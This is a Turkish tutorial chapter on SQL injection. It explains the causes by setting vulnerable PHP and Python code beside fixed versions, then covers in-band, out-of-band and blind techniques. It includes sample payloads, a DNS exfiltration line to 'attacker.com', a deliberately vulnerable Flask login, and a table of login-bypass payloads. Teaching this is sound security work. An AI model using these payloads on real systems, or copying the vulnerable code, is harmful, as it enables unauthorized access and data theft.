---
title: "Bölüm 6 - SQL Injection'a Giriş, Türleri ve Login Bypass"
ana-not: "[[00_SQL_Injection_İndeks]]"
tarih: 2026-12-20
aliases:
  - SQL Injection Türleri
  - Login Bypass
  - SQLi Login Bypass
tags:
  - siber-guvenlik
  - web
  - sql-injection
  - login-bypass
---

# Bölüm 6 - SQL Injection'a Giriş, Türleri ve Login Bypass

> 📚 [İndeks](00_SQL_Injection_%C4%B0ndeks.md) · ⬅️ [Bölüm 5](05_%C3%96zel_Karakterler.md)

> [!WARNING]
> **Yasal uyarı**
> Payload'ları yalnızca kendi lab ortamında veya izinli hedeflerde dene.

SQL Injection, bir saldırganın zararlı SQL komutlarını, bir uygulamanın veritabanına gönderdiği sql sorgularına ekleyerek veritabanını manipüle ettiği bir saldırı türüdür. Bu saldırılar, veritabanındaki verilere izinsiz erişim sağlayabilir, verileri değiştirebilir veya silebilir ve sistemlere zarar verebilir.

> 🖼️ *Ders görseli (kaynak metinde bu yerde görsel vardı; görsel gelmedi)*

## SQL Injection Zafiyetine Sebep Olan Durumlar

SQL Injection zafiyetleri, web uygulamalarında sıklıkla rastlanan güvenlik açıklarından biridir ve genellikle kötü programlama uygulamaları sonucunda meydana gelir. Bu bölümde, SQL Injection zafiyetlerine neden olan temel durumları inceleyelim.

### Dinamik Sorgu Yapılandırması

SQL Injection zafiyetlerinin en yaygın sebeplerinden biri, kullanıcı girdilerinin kontrolsüz bir şekilde SQL sorgularına dahil edilmesidir.

**Zafiyetli Kod**

```
$username = $_GET['username'];
$query = "SELECT * FROM users WHERE username = '$username'";
$result = mysqli_query($conn, $query);
```

**Zafiyet Giderilmiş Kod**

```
$username = $_GET['username'];
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ?");
$stmt->bind_param("s", $username);
$stmt->execute();
$result = $stmt->get_result();
```

### Yetersiz Girdi Doğrulaması

Güvenli olmayan girdi doğrulaması veya girdi temizleme işlemleri de SQL Injection zafiyetlerine yol açabilir. Uygulamalar, kullanıcı girdilerini doğru şekilde doğrulamalı ve temizlemelidir.

**Zafiyetli Kod**

```
$username = $_GET['username'];
$query = "SELECT * FROM users WHERE username = '$username'";
$result = mysqli_query($conn, $query);
```

**Zafiyet Giderilmiş Kod**

```
$username = $_GET['username'];
if (preg_match('/^[a-zA-Z0-9_]{1,15}$/', $username)) {
    $stmt = $conn->prepare("SELECT * FROM users WHERE username = ?");
    $stmt->bind_param("s", $username);
    $stmt->execute();
    $result = $stmt->get_result();
} else {
    echo "Invalid username.";
}
```

### Hata Mesajlarının Açık Olması

SQL hata mesajlarının kullanıcıya açık bir şekilde gösterilmesi, saldırganların veritabanı yapısını çözümlemesine olanak tanır. Saldırganlar bu bilgileri, daha sofistike saldırılar için kullanabilir.

**Zafiyetli Kod**

```
$result = mysqli_query($conn, $query);
if (!$result) {
    die("SQL error: " . mysqli_error($conn));
}
```

**Zafiyet Giderilmiş Kod**

```
$result = mysqli_query($conn, $query);
if (!$result) {
    error_log("SQL error: " . mysqli_error($conn)); // Log the error
    die("An error occurred. Please try again later.");
}
```

## SQL Injection Türleri

> 🖼️ *SQL Injection Türleri (kaynak metinde bu yerde görsel vardı; görsel gelmedi)*

### In-Band

In-Band SQL Injection, saldırganın verileri aynı kanal üzerinden hem gönderip hem alabildiği durumlardır. Bu tür, genellikle bilgi sızdırmak için kullanılan en yaygın yoldur.

#### 1. Error Based SQL Injection

Bu teknik, uygulamanın veritabanından hata mesajları göstermesini tetikleyerek veritabanı yapısını öğrenmeye dayanır. Saldırgan, sorguda bilinçli hatalar yaparak hata mesajlarından yararlanır.

**SQL Injection Payloadı İçeren Örnek SQL Sorgusu**

```
SELECT * FROM users WHERE id = 1 AND extractvalue(1,concat(0x3a,(SELECT @@version)));
```

#### 2. Union Based SQL Injection

Union operatörü kullanılarak gerçekleştirilen bir saldırıdır. Saldırgan, orijinal sorguya UNION anahtar kelimesi ile ek sorgular ekleyerek ekstra veri çekmeyi amaçlar.

**SQL Injection Payloadı İçeren Örnek SQL Sorgusu**

```
SELECT username, password FROM users WHERE id = 1 UNION SELECT credit_card, pin FROM customers;
```

### Out of Band

Bu tür SQL Injection, verilerin başka bir kanal veya protokol kullanılarak alındığı durumlardır. Genellikle DNS veya HTTP istekleri üzerinden veri sızdırılmasını içerir.

**SQL Injection Payloadı İçeren Örnek SQL Sorgusu**

```
SELECT load_file(concat('\\\\', (SELECT @@version), '.attacker.com\\abc'));
```

Bu payload, veritabanı sürüm bilgisini bir DNS sorgusu ile saldırganın kontrol ettiği bir sunucuya sızdırmayı dener. Yalnızca Windows üzerinde çalışan, FILE yetkisi olan ve secure_file_priv kısıtı olmayan MySQL'de çalışır.

### Blind

Blind SQL Injection, veritabanı yapısı veya veriler hakkında doğrudan bilgi alınamadığında kullanılır.

#### 1. Boolean Based

Sorgunun doğru veya yanlış dönmesine bağlı olarak veri çıkarılabilir. Saldırgan, koşullu sorgular göndererek uygulama cevaplarından yola çıkarak veritabanı içeriğini tahmin eder.

**SQL Injection Payloadı İçeren Örnek SQL Sorgusu**

```
SELECT * FROM users WHERE username = 'admin' AND substring(password,1,1) = 'a';
```

Bu sorgu, admin kullanıcısının şifresinin ilk harfinin 'a' olup olmadığını kontrol eder.

#### 2. Time Based

Sorgu sonucuna bağlı olarak bir zaman gecikmesi oluşturularak çalışır. Sorgunun doğru olduğu durumlarda, belirli bir zaman gecikmesi meydana gelir.

**SQL Injection Payloadı İçeren Örnek SQL Sorgusu**

```
SELECT * FROM users WHERE username = 'admin' AND IF(1=1, sleep(10), false);
```

Bu sorgu, koşul doğru olduğunda veritabanını 10 saniye bekletir. Yanıtın gecikmesi, sorgunun doğru olduğunu gösterir.

## Login Bypass

SQL Injection, basit bir güvenlik zafiyeti olmasına rağmen, kötü niyetli kullanıcıların uygulamalar üzerinde ciddi zararlar verebileceğini gösteren güçlü bir örnektir. Bu örnekte, Python ile geliştirilmiş olan bir login panelinde SQL Injection ile nasıl oturum açılabileceğini adım adım inceleyelim.

Diyelim ki basit bir web uygulamasında kullanıcı adı ve şifre ile giriş yapılabilen bir login panelimiz var. Bu login panelinin arka planında çalışan Python kodu, kullanıcı girdilerini doğrudan SQL sorgusuna ekliyor. Bu da, SQL Injection zafiyetine neden oluyor.

### Örnek Uygulama Kodu

Aşağıdaki Python script'i, Flask gibi bir web framework kullanılarak basit bir login işlemi için yazılmıştır.

```
from flask import Flask, request, render_template_string
import sqlite3

app = Flask(__name__)

@app.route('/login', methods=['GET', 'POST'])
def login():
    error = ''
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']

        conn = sqlite3.connect('database.db')
        cursor = conn.cursor()

        query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
        cursor.execute(query)
        result = cursor.fetchone()

        if result:
            return "Welcome, " + result[1]  # result[1] is the username
        else:
            error = 'Invalid credentials'
    return render_template_string('<form method="post">Username: <input name="username" type="text"><br>Password: <input name="password" type="text"><br><input type="submit" value="Login"></form>{{ error }}', error=error)

if __name__ == '__main__':
    app.run(debug=True)
```

Bu kodda, kullanıcı adı ve şifre doğrudan SQL sorgusuna ekleniyor (query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"), bu da SQL Injection'a açık bir durum yaratıyor.

Kullanıcının normalde şifreyle giriş yapması gereken bu sisteme, SQL Injection kullanarak şifre bilgisine sahip olmadan giriş yapabiliriz. Kullanıcı adı alanına aşağıdaki gibi bir değer girilerek bu yapılabilir.

Payload: `admin' --`

Kullanıcı adı alanı için gönderilen bu payload python kodundaki SQL sorgusunu şu hale çevirir:

```
SELECT * FROM users WHERE username='admin' --' AND password=''
```

Burada -- işareti, SQL'de yorum başlatmak için kullanılır ve sorgunun geri kalan kısmını etkisiz hale getirir. Bu durumda, şifre kontrolü yapılmadan sadece kullanıcı adına bakılır ve eğer admin kullanıcısı varsa, doğrudan sisteme giriş yapılır.

Örnek uygulama SQLite kullandığı için -- hemen ardından gelen karakterle de çalışır. MySQL'de -- işaretinden sonra boşluk gerekir; bu yüzden MySQL'de payload admin'-- - ya da admin'# olarak yazılır.

### Sık Kullanılan Login Bypass Payload'ları

Giriş formunun arka planında şu sorgunun çalıştığını varsayalım (MySQL):

```
SELECT * FROM users WHERE username = '<kullanıcı adı>' AND password = '<parola>';
```

| Payload | Girildiği alan | Oluşan sorgu (WHERE kısmı) | Neden çalışır |
|---|---|---|---|
| `admin'-- -` | Kullanıcı adı | `username = 'admin'-- -' AND password = ''` | Tırnağı kapatır, parola kontrolü yoruma döner. admin kullanıcısı varsa onunla girilir |
| `admin'#` | Kullanıcı adı | `username = 'admin'#' AND password = ''` | Aynısı, MySQL'in # yorumuyla |
| `' OR 1=1-- -` | Kullanıcı adı | `username = '' OR 1=1-- -' AND ...` | Koşul her satır için doğru olur, bütün kullanıcılar döner; uygulama genellikle ilkiyle (çoğu zaman yönetici) oturum açar |
| `' OR 1=1 LIMIT 1-- -` | Kullanıcı adı | `username = '' OR 1=1 LIMIT 1-- -' ...` | Uygulama tek kayıt bekliyorsa tek satır döndürür |
| `' OR '1'='1` | Kullanıcı adı ve parola | `username = '' OR '1'='1' AND password = '' OR '1'='1'` | Yorum kullanmadan, tırnakları sorgunun kendi tırnaklarıyla kapatır |
| `" OR 1=1-- -` | Kullanıcı adı | `username = "" OR 1=1-- -" ...` | Sorgu değeri çift tırnakla yazıyorsa |
| `') OR 1=1-- -` | Kullanıcı adı | `(username = '') OR 1=1-- -') ...` | Değer parantez içinde yazılıyorsa önce parantez kapatılır |
| `1 OR 1=1` | Sayısal alan (ör. id) | `id = 1 OR 1=1` | Değer tırnaksız yazılıyorsa tırnak gerekmez |

Hangi payload'ı seçeceğiz? Değerin sorguya nasıl yazıldığını bilmediğimiz için önce tek tırnak (') gönderip hata ya da farklı bir sayfa alıp almadığımıza bakarız. Tek tırnak sorguyu bozuyorsa değer tek tırnakla yazılıyordur; çift tırnak bozuyorsa çift tırnakla; ikisi de bozmuyorsa alan sayısal olabilir. Ardından uygun payload'ı deneriz.

Not: Uygulama parolayı sorguda değil, kullanıcıyı çektikten sonra kendi kodunda (ör. hash karşılaştırarak) kontrol ediyorsa, sorgunun kullanıcı döndürmesi giriş için yetmez ve bu payload'lar çalışmaz.

### Güvenlik Önerisi

Bu tür zafiyetleri önlemek için, uygulamaların girdi doğrulaması yapması ve SQL sorgularını parametreleştirilmiş sorgular kullanarak oluşturması gerekir. Python'da bu, SQLite3 kütüphanesiyle şu şekilde yapılabilir:

```
query = "SELECT * FROM users WHERE username=? AND password=?"
cursor.execute(query, (username, password))
```

Bu yöntem, girdilerin doğrudan sorguya eklenmesini engeller ve SQL Injection saldırılarını büyük ölçüde önler.

---
> 📚 [İndeks](00_SQL_Injection_%C4%B0ndeks.md) · ⬅️ [Bölüm 5](05_%C3%96zel_Karakterler.md) · ➡️ [Bölüm 7](07_UNION_Based_SQL_Injection.md)
